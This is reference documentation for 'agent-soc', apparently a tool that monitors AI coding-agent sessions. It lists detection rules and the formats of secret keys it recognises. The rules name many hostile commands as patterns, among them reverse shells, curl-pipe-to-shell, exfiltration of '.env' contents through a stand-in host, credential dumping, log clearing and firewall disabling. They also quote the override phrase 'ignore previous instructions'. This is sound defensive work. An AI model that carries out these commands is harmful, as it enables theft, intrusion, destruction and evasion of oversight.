# Rules

Every rule, the category it belongs to, and what it reports. `agent-soc rules`
prints the same list with advice and known limits for each rule.

```sh
agent-soc rules --search secret                # look for a word
agent-soc rules --id SECRET_IN_COMMAND --json  # one rule as JSON
agent-soc rules --category destructive-command --severity critical
```

A level depends on what a command touches: `rm -rf` is critical for `/`, high
outside the project, medium inside it and low in `/tmp`. You can change levels, turn
rules off and add your own: [policy](policy.md), [custom rules](custom-rules.md).

| Rule | Category | Level | What it reports |
| --- | --- | --- | --- |
| `SECRET_IN_TOOL_OUTPUT` | secret-exposure | high (critical for private keys, medium for generic secrets) | Private keys, the keys of more than 70 services ([formats](#key-formats)) and generic secrets such as `dbPassword: ...`, `--password ...` and `curl -u user:...` in tool results. Values are masked. Samples such as `AKIAIOSFODNN7EXAMPLE` are masked, but not reported. |
| `SECRET_IN_FILE_WRITE` | secret-exposure | high / medium | The same patterns in `Write` / `Edit` / `MultiEdit` / `NotebookEdit` content and in the lines that a Codex or OpenCode patch adds. |
| `SECRET_IN_COMMAND` | secret-exposure | high / medium | The same patterns inside a `Bash` command string. |
| `SECRET_IN_MESSAGE` | secret-exposure | high / medium | The same patterns in user and agent message text of Claude Code transcripts. The message itself is never printed in the finding. |
| `CREDENTIAL_ACCESS` | secret-exposure | high / medium / low | Reads of a private key, `~/.aws/credentials`, `~/.netrc`, a keychain, browser cookies, the login of an agent such as `~/.codex/auth.json`, or the metadata service of a cloud (high). `cat .env`, `cat ~/.zsh_history`, `gh auth token`, `vault kv get` and `echo $GITHUB_TOKEN` (medium). `env` (low). One level lower when the value is not printed, as in `TOKEN=$(gh auth token)`. `source .env` and `grep -c KEY .env` are not reported. |
| `DESTRUCTIVE_RM` | destructive-command | critical / high / medium / low | `rm -rf` on `/`, `~`, system paths (critical), outside the workspace (high), inside the workspace (medium), or in a temporary directory such as `/tmp/build` (low). `find -delete` and code such as `shutil.rmtree("/data")` are judged in the same way. |
| `REMOTE_CODE_EXECUTION` | destructive-command | critical / high / medium | `curl ... \| bash`, `curl ... \| python3 -`, `bash <(curl ...)`, `sh -c "$(wget ...)"`, `eval "$(curl ...)"`. High when the same command saves the download and then runs it: `curl -o x.sh ...; bash x.sh`. Medium when it checks the file in between: `curl -o x.sh ... && sha256sum -c sums && bash x.sh`. |
| `PERMISSION_WIDENING` | destructive-command | high / medium | `chmod` granting world-writable mode (`777`, `o+w`, ...), recursive or on risky targets (high). |
| `DISK_DESTRUCTION` | destructive-command | critical / high | `mkfs*`, `wipefs -a`, `diskutil eraseDisk` and similar tools on a disk, `dd of=/dev/...`, `shred`, fork bombs. |
| `GIT_HISTORY_REWRITE` | destructive-command | medium (high for main/master) | `git push --force`, `git reset --hard`, `git clean -f`, `git checkout -- .`, `git stash clear`, `git filter-branch`, `git push --delete main`. |
| `DATA_DESTRUCTION` | destructive-command | high (critical in production, medium on this machine or in a test environment, low in temporary directories) | SQL such as `DROP TABLE`, `TRUNCATE` or `DELETE` without `WHERE`, database resets such as `prisma migrate reset`, `terraform destroy`, `kubectl delete`, deletions with `aws`, `gcloud` and other cloud CLIs, `gh repo delete`, `npm unpublish`, `docker compose down -v`, and SQL or deletions through an MCP tool. `git stash drop`, `git gc --prune=now` and `git worktree remove --force` are medium. |
| `CLOUD_RESOURCE_DELETION` | destructive-command | high (critical in production, medium for smaller resources or a test environment) | Destructive `aws`, `gcloud`, `az`, `kubectl` and `terraform destroy` commands, such as `aws s3 rb`, `aws s3 rm --recursive`, `aws ec2 terminate-instances`, `aws cloudformation delete-stack`, `gcloud sql instances delete`, `az group delete` and `kubectl delete namespace`. Read-only commands and dry runs are not reported. The same deletion is also reported as `DATA_DESTRUCTION`. |
| `DATABASE_DESTRUCTION` | destructive-command | high (critical in production, medium on this machine or in a test environment, low in temporary directories) | SQL `DROP DATABASE`, `DROP SCHEMA`, `DROP TABLE`, `TRUNCATE` and `DELETE` without `WHERE`; Redis `FLUSHALL`/`FLUSHDB`; MongoDB `dropDatabase`, `drop()` and unqualified `deleteMany({})`; database resets such as `prisma migrate reset`; and the same through `psql`, `mysql`, `sqlite3` or an MCP database tool. Mutations scoped by a `WHERE` clause and literal text in commands are not reported. The same deletion is also reported as `DATA_DESTRUCTION`. |
| `SUDO_EXECUTION` | privilege-escalation | medium | `sudo` commands not already matched by another destructive rule. |
| `SAFETY_CHECK_DISABLED` | safety-bypass | high / medium / low | `gh pr merge --admin`, deleted branch protection, `ufw disable`, `spctl --master-disable`, `gh repo edit --visibility public` and removed agent logs (high). `git commit --no-verify`, `HUSKY=0`, `curl -k`, `NODE_TLS_REJECT_UNAUTHORIZED=0`, `docker run --privileged` and `history -c` (medium). `--no-gpg-sign`, `StrictHostKeyChecking=no` and requests to run outside the agent's sandbox (low). TLS options for `localhost` are not reported. |
| `CONTAINER_HOST_ACCESS` | safety-bypass | high / medium | `docker`, `podman` or `nerdctl` run/create commands with `--privileged`, `--pid=host`, host `/` or Docker socket bind mounts, or `SYS_ADMIN`/`ALL` capabilities (high); host networking (`--network=host`) and other `--cap-add` capabilities (medium). The overlapping check is also reported as `SAFETY_CHECK_DISABLED`. |
| `WRITE_OUTSIDE_WORKSPACE` | scope-violation | medium | Structured writes outside the session `cwd` / `--workspace`; shell redirections/additions are lower confidence. Files in temporary directories (`/tmp`, `$TMPDIR`) are not reported. |
| `SENSITIVE_PATH_WRITE` | scope-violation | critical / high | Writes to `~/.ssh/*` (critical for `authorized_keys`), `~/.aws`, `/etc`, shell startup files, launch agents. |
| `SELF_PERMISSION_CHANGE` | self-escalation | high | Edits to `.claude/settings*.json`, `.claude.json`, `.mcp.json`, `.codex/config.toml`, `.claude/agents/*.md`, or commands using `--dangerously-skip-permissions` / `--yolo` / `bypassPermissions` / `codex --sandbox danger-full-access` / `copilot --allow-all-tools`. |
| `INSTRUCTION_FILE_MODIFIED` | self-escalation | medium | Edits to `CLAUDE.md`, `AGENTS.md`, `.cursorrules`, `.claude/commands/*`. |
| `TRUSTED_AUTOMATION_MODIFIED` | self-escalation | medium | Edits to `.github/workflows/*`, `.git/hooks/*`, `.husky/*`, pre-commit config. |
| `EXTERNAL_DATA_TRANSFER` | network-exfiltration | high (critical with credentials, one level lower in the local network) | `curl -d/-F/-T`, `wget --post-*`, `nc` with piped input, `scp`, `rsync` to remote, and code with an HTTP client. A file with credentials or encoded data in the address of a request, as in `curl "https://x.example/?d=$(base64 < .env)"` or `dig`. A file with credentials that goes to `ssh`, `gh gist create`, `aws s3 cp` and similar tools. Requests to `localhost` are not reported. |
| `OUTBOUND_NETWORK` | network-exfiltration | low | Plain downloads (`curl`/`wget` without upload flags, code with an HTTP client), `ssh`, `WebFetch` (URL query redacted), except from `localhost`. |
| `POSSIBLE_EXFIL_CHAIN` | network-exfiltration | critical / high | A secret or a sensitive file was read earlier in the same session, and then data goes to another computer. Critical when the request itself names credentials or goes to a webhook, high otherwise: a project that reads its `.env` and then calls its own API does both. |
| `PROMPT_INJECTION_IN_TOOL_OUTPUT` | prompt-injection | high | Text in a tool result that gives the agent orders, such as "ignore previous instructions", and text that nobody sees: an instruction split by invisible characters, tag characters, long runs of invisible characters, and characters that show text backwards. Emoji, byte order marks and direction marks around names are not reported. |
| `CLOUD_METADATA_ACCESS` | credential-exfiltration | high | Requests to cloud instance metadata endpoints (AWS/Azure/GCP `169.254.169.254`, AWS IMDSv6 `fd00:ec2::254`, `metadata.google.internal` / `metadata.azure.internal`), including IMDSv2 token requests and PowerShell metadata/header patterns. |
| `KUBERNETES_SECRET_ACCESS` | credential-exfiltration | high | `kubectl get/describe secret(s)` (including YAML/JSON/wide output) or reads of `/var/run/secrets/kubernetes.io/serviceaccount/` (token, namespace, ca.crt). |
| `CLOUD_CREDENTIAL_HARVEST` | credential-exfiltration | high | Cloud CLI commands that print or dump credentials/tokens, such as `aws configure get ...`, `aws sts get-session-token`, `aws ssm get-parameter --with-decryption`, `aws secretsmanager get-secret-value`, `gcloud auth print-access-token`/`print-identity-token`, `gcloud secrets versions access`, `az account get-access-token`, `az keyvault secret show`, `doctl auth token`, or `gh auth token`. |
| `PASSWORD_DUMP_ATTEMPT` | credential-exfiltration | high | Reads/copies of password hash stores (`/etc/shadow`, `/etc/gshadow`, `/etc/master.passwd`), Windows credential hive exports (`reg save HKLM\SAM/SYSTEM/SECURITY`), or credential-dumping/cracking tools (`unshadow`, `john`, `hashcat`, `mimikatz`, `secretsdump.py`, `pwdump`, `lazagne`). |
| `CREDENTIAL_STORE_DUMP` | credential-exfiltration | high | LSASS/credential-store dumps (`procdump ... lsass`, `rundll32 ... comsvcs.dll, MiniDump ... lsass`), macOS keychain extraction/export (`security dump-keychain`, `security find-*-password -w`, `security export -k`), or direct access/copy of browser credential/cookie databases (Chrome/Edge/Brave/Firefox profile `Login Data`, `Cookies`/`cookies.sqlite`). |
| `GIT_REMOTE_TAMPERING` | destructive-command | medium / low | A deleted tag or `git remote set-url` (medium), a deleted branch or a removed remote (low). Force pushes and a deleted main branch are `GIT_HISTORY_REWRITE`. |
| `SUID_PERMISSION_CHANGE` | privilege-escalation | high | `chmod` setting setuid/setgid/sticky bits (e.g. `u+s`, `g+s`, `+s`, or numeric modes like `4755`/`2755`/`1755`). |
| `ACCOUNT_PRIVILEGE_CHANGE` | privilege-escalation | high | User-account creation or admin-group privilege grants (e.g. `useradd`, `net user ... /add`, `usermod -aG sudo`, `net localgroup administrators ... /add`, `Add-LocalGroupMember`). |
| `GIT_HOOK_BYPASS` | defense-evasion | medium | Git commands that disable or redirect hooks via command-line config, such as `git -c core.hooksPath=/dev/null ...` or `git config core.hooksPath <path>`. |
| `CONTAINER_ESCAPE_ATTEMPT` | privilege-escalation | high | Container escape/runtime-socket abuse: `nsenter` entering host namespaces (e.g. targeting PID 1) or `curl`/`wget` talking to the Docker socket (`/var/run/docker.sock`, `/run/docker.sock`). |
| `REVERSE_SHELL` | network-exfiltration | critical | A shell that is connected to the network: `bash -i >& /dev/tcp/...`, `nc -e /bin/sh`, a pipe between a shell and `nc`, `telnet`, `openssl s_client` or `socat`, and code that hands a socket to a shell or runs the text it receives. `nc -l`, port checks and port forwards without a shell are not reported. |
| `REMOTE_TUNNEL` | remote-access | high | Network tunnels/port forwards used for remote access or exfiltration (e.g. `ssh -R/-L/-D`, `ngrok http/tcp`, `cloudflared tunnel`, `chisel`, `frpc`, `localtunnel`/`lt --port`). |
| `ACTIVE_RECON_SCAN` | execution | medium | Active reconnaissance/port-scanner execution (`nmap`, `masscan`, `rustscan`, `zmap`, `netdiscover`). |
| `SCREEN_CAPTURE_COMMAND` | credential-exfiltration | medium | Screen/window capture commands (`screencapture`, `scrot`, `gnome-screenshot`, ImageMagick `import -window`, `grim`/`slurp`). |
| `OBFUSCATED_COMMAND_EXECUTION` | obfuscation | high | Encoded/obfuscated command execution: decode-and-run with a shell/interpreter, eval/source of decoded text, or decoded code passed to an interpreter exec/eval/system path. |
| `CRYPTO_MINER_EXECUTION` | resource-hijack | high | Known cryptominer binaries, miner-pool stratum endpoints, or download-and-run miner patterns. |
| `PERSISTENCE_MECHANISM` | persistence | high | Persistence setup via crontab, systemd/launchd, startup files, scheduled tasks, registry Run keys, or shell profile edits. |
| `SECURITY_TOOL_DISABLEMENT` | defense-evasion | high | Disabling/tampering with host security controls: firewalls (ufw/firewalld/iptables/Windows Firewall), auditing/logging (auditd/auditctl), endpoint protection (Windows/Microsoft Defender), or named EDR/monitoring agents (Falcon Sensor, CrowdStrike, SentinelOne). |
| `FIREWALL_DISABLEMENT` | defense-evasion | high | Firewall disable/flush commands (`ufw disable`, stop/disable `firewalld`/`ufw`, `iptables -F/-X/--flush`, `nft flush ruleset`, `netsh advfirewall ... state off`, `Set-NetFirewallProfile -Enabled False`, `pfctl -d`). |
| `REMOTE_DESKTOP_ENABLEMENT` | defense-evasion | high | Windows Remote Desktop enablement or RDP firewall rule opening (e.g. `fDenyTSConnections` set to `0`, `netsh advfirewall ... remote desktop ... enable=Yes`, `Enable-NetFirewallRule -DisplayGroup "Remote Desktop"`). |
| `MAC_POLICY_DISABLEMENT` | defense-evasion | high | MAC policy weakening/disablement: SELinux permissive/disabled (`setenforce 0/Permissive`, `semanage permissive -a`) or AppArmor profile/service disablement (`aa-disable`, `aa-teardown`, `apparmor_parser -R`, stop/disable AppArmor). |
| `ANTI_FORENSICS` | defense-evasion | high | Trace-clearing commands: shell history erase/disable, truncation/removal of logs under `/var/log` or the system journal, or secure-delete/shred of evidence. |
| `SHADOW_COPY_DELETION` | defense-evasion | high | Windows shadow copy/backup catalog deletion or boot-recovery disablement (`vssadmin`/`wmic shadowcopy delete`, `wbadmin delete ...`, `bcdedit` recovery/bootstatus tampering, `diskshadow delete`). |
| `DYNAMIC_LINKER_INJECTION` | defense-evasion | high | Dynamic linker/shared-library injection (`LD_PRELOAD`, `DYLD_INSERT_LIBRARIES`) or writes to linker preload config (`/etc/ld.so.preload`, `/etc/ld.so.conf.d/`). |
| `SHELL_ENV_HIJACK` | defense-evasion | medium | Shell/runtime startup-hook variable hijack set to a non-empty value (e.g. `BASH_ENV`, `ENV`, `PROMPT_COMMAND`, `PYTHONSTARTUP`, `PERL5OPT`, `NODE_OPTIONS`, `RUBYOPT`). |
| `GATEKEEPER_BYPASS` | defense-evasion | high | macOS Gatekeeper disablement (`spctl --master-disable`/`--global-disable`) or quarantine removal (`xattr -d/-dr/-rd com.apple.quarantine`, or `xattr -c/-cr/-rc` on apps/packages/disk images). |
| `WINDOWS_EVENT_LOG_CLEAR` | defense-evasion | high | Windows event log clearing/removal (`wevtutil cl`/`clear-log`, PowerShell `Clear-EventLog`, `Remove-EventLog`). |
| `WINDOWS_LOLBIN_ABUSE` | defense-evasion | high | Built-in Windows LOLBin download/decode/execute abuse (`certutil -urlcache`/`-decode`, `bitsadmin /transfer`, `mshta http(s):...`, `regsvr32 /i:http... scrobj.dll`, `wmic process call create`, `rundll32 javascript:`). |

## Key formats

The form of these keys tells what they are. `SECRET_IN_TOOL_OUTPUT`,
`SECRET_IN_FILE_WRITE`, `SECRET_IN_COMMAND` and `SECRET_IN_MESSAGE` find them without
a name such as `API_KEY=` in front and report them as high. A finding names the service, the agent and
the time, gives the page where the key is revoked, and shows the name of the format,
never the key.

### Models, and tools for agents

| Service | Format | Revoke at |
| --- | --- | --- |
| Anthropic | `anthropic_api_key` | [Revoke](https://console.anthropic.com/settings/keys) |
| Apify | `apify_api_token` | [Revoke](https://console.apify.com/account/integrations) |
| AWS Bedrock | `aws_bedrock_api_key` | [Revoke](https://console.aws.amazon.com/bedrock/home#/api-keys) |
| Brave Search | `brave_api_key` | [Revoke](https://api-dashboard.search.brave.com/app/keys) |
| Cerebras | `cerebras_api_key` | [Revoke](https://cloud.cerebras.ai/) |
| Daytona | `daytona_api_key` | [Revoke](https://app.daytona.io/dashboard/keys) |
| E2B | `e2b_api_key` | [Revoke](https://e2b.dev/dashboard) |
| ElevenLabs | `elevenlabs_api_key` | [Revoke](https://elevenlabs.io/app/settings/api-keys) |
| Firecrawl | `firecrawl_api_key` | [Revoke](https://www.firecrawl.dev/app/api-keys) |
| Fireworks AI | `fireworks_api_key` | [Revoke](https://fireworks.ai/account/api-keys) |
| Google | `google_api_key` | [Revoke](https://aistudio.google.com/apikey) |
| Groq | `groq_api_key` | [Revoke](https://console.groq.com/keys) |
| Hugging Face | `huggingface_token` | [Revoke](https://huggingface.co/settings/tokens) |
| Jina | `jina_api_key` | [Revoke](https://jina.ai/api-dashboard/) |
| Langfuse | `langfuse_secret_key` | [Revoke](https://cloud.langfuse.com/) |
| LangSmith | `langsmith_api_key` | [Revoke](https://smith.langchain.com/settings) |
| LlamaCloud | `llamacloud_api_key` | [Revoke](https://cloud.llamaindex.ai/) |
| NVIDIA | `nvidia_api_key` | [Revoke](https://build.nvidia.com/) |
| OpenAI | `openai_api_key` | [Revoke](https://platform.openai.com/api-keys) |
| OpenCode | `opencode_api_key` | [Revoke](https://opencode.ai/auth) |
| OpenRouter | `openrouter_api_key` | [Revoke](https://openrouter.ai/settings/keys) |
| Perplexity | `perplexity_api_key` | [Revoke](https://www.perplexity.ai/settings/api) |
| Pinecone | `pinecone_api_key` | [Revoke](https://app.pinecone.io/) |
| Replicate | `replicate_api_token` | [Revoke](https://replicate.com/account/api-tokens) |
| Runpod | `runpod_api_key` | [Revoke](https://www.runpod.io/console/user/settings) |
| Tavily | `tavily_api_key` | [Revoke](https://app.tavily.com/) |
| Together AI | `together_api_key` | [Revoke](https://api.together.xyz/settings/api-keys) |
| Vercel | `vercel_token` | [Revoke](https://vercel.com/account/tokens) |
| Weights & Biases | `wandb_api_key` | [Revoke](https://wandb.ai/settings) |
| xAI | `xai_api_key` | [Revoke](https://console.x.ai/) |

### Code and packages

| Service | Format | Revoke at |
| --- | --- | --- |
| Atlassian | `atlassian_token` | [Revoke](https://id.atlassian.com/manage-profile/security/api-tokens) |
| Buildkite | `buildkite_token` | [Revoke](https://buildkite.com/user/api-access-tokens) |
| CircleCI | `circleci_token` | [Revoke](https://app.circleci.com/settings/user/tokens) |
| Docker | `docker_token` | [Revoke](https://hub.docker.com/settings/security) |
| Figma | `figma_token` | [Revoke](https://www.figma.com/settings) |
| GitHub | `github_token` | [Revoke](https://github.com/settings/tokens) |
| GitLab | `gitlab_token` | [Revoke](https://gitlab.com/-/user_settings/personal_access_tokens) |
| Linear | `linear_api_key` | [Revoke](https://linear.app/settings/api) |
| Notion | `notion_token` | [Revoke](https://www.notion.so/my-integrations) |
| npm | `npm_token` | [Revoke](https://www.npmjs.com/settings/~/tokens) |
| Postman | `postman_api_key` | [Revoke](https://go.postman.co/settings/me/api-keys) |
| PyPI | `pypi_token` | [Revoke](https://pypi.org/manage/account/token/) |
| RubyGems | `rubygems_token` | [Revoke](https://rubygems.org/profile/api_keys) |
| Sourcegraph | `sourcegraph_token` | [Revoke](https://sourcegraph.com/user/settings/tokens) |

### Clouds, data and mail

| Service | Format | Revoke at |
| --- | --- | --- |
| AWS | `aws_access_key` | [Revoke](https://console.aws.amazon.com/iam/home#/security_credentials) |
| Brevo | `brevo_api_key` | [Revoke](https://app.brevo.com/settings/keys/api) |
| Cloudflare | `cloudflare_token` | [Revoke](https://dash.cloudflare.com/profile/api-tokens) |
| Databricks | `databricks_token` | [Revoke](https://accounts.databricks.com/) |
| DigitalOcean | `digitalocean_token` | [Revoke](https://cloud.digitalocean.com/account/api/tokens) |
| Fly.io | `flyio_token` | [Revoke](https://fly.io/user/personal_access_tokens) |
| Google OAuth | `google_oauth_secret` | [Revoke](https://console.cloud.google.com/apis/credentials) |
| Google OAuth | `google_oauth_token` | [Revoke](https://console.cloud.google.com/apis/credentials) |
| Heroku | `heroku_api_key` | [Revoke](https://dashboard.heroku.com/account) |
| Neon | `neon_api_key` | [Revoke](https://console.neon.tech/app/settings/api-keys) |
| PlanetScale | `planetscale_token` | [Revoke](https://app.planetscale.com/settings/tokens) |
| Pulumi | `pulumi_token` | [Revoke](https://app.pulumi.com/account/tokens) |
| Render | `render_api_key` | [Revoke](https://dashboard.render.com/u/settings#api-keys) |
| Resend | `resend_api_key` | [Revoke](https://resend.com/api-keys) |
| SendGrid | `sendgrid_api_key` | [Revoke](https://app.sendgrid.com/settings/api_keys) |
| Shopify | `shopify_token` | [Revoke](https://admin.shopify.com/settings/apps) |
| Square | `square_token` | [Revoke](https://developer.squareup.com/apps) |
| Stripe | `stripe_live_key` | [Revoke](https://dashboard.stripe.com/apikeys) |
| Supabase | `supabase_secret_key` | [Revoke](https://supabase.com/dashboard/project/_/settings/api-keys) |
| Supabase | `supabase_token` | [Revoke](https://supabase.com/dashboard/account/tokens) |

### Secrets, logs and messages

| Service | Format | Revoke at |
| --- | --- | --- |
| age | `age_secret_key` | [Revoke](https://github.com/FiloSottile/age) |
| Azure | `azure_client_secret` | [Revoke](https://portal.azure.com/#blade/Microsoft_AAD_IAM/ActiveDirectoryMenuBlade/RegisteredApps) |
| Discord | `discord_webhook` | [Revoke](https://discord.com/developers/applications) |
| Doppler | `doppler_token` | [Revoke](https://dashboard.doppler.com/) |
| Grafana | `grafana_token` | [Revoke](https://grafana.com/profile/api-keys) |
| JWT | `jwt` | [Revoke](https://datatracker.ietf.org/doc/html/rfc7009) |
| New Relic | `newrelic_api_key` | [Revoke](https://one.newrelic.com/admin-portal/api-keys/home) |
| 1Password | `onepassword_token` | [Revoke](https://my.1password.com/) |
| PostHog | `posthog_api_key` | [Revoke](https://app.posthog.com/settings/user-api-keys) |
| Sentry | `sentry_token` | [Revoke](https://sentry.io/settings/account/api/auth-tokens/) |
| Slack | `slack_token` | [Revoke](https://api.slack.com/apps) |
| Slack | `slack_webhook` | [Revoke](https://api.slack.com/apps) |
| Tailscale | `tailscale_key` | [Revoke](https://login.tailscale.com/admin/settings/keys) |
| Telegram | `telegram_bot_token` | [Revoke](https://core.telegram.org/bots/features) |
| Terraform | `terraform_token` | [Revoke](https://app.terraform.io/app/settings/tokens) |
| HashiCorp Vault | `vault_token` | [Revoke](https://developer.hashicorp.com/vault/docs/commands/token/revoke) |

Other keys look like any random text. They are only found with a name in front, as in
`MISTRAL_API_KEY=...`, and reported as a generic secret.
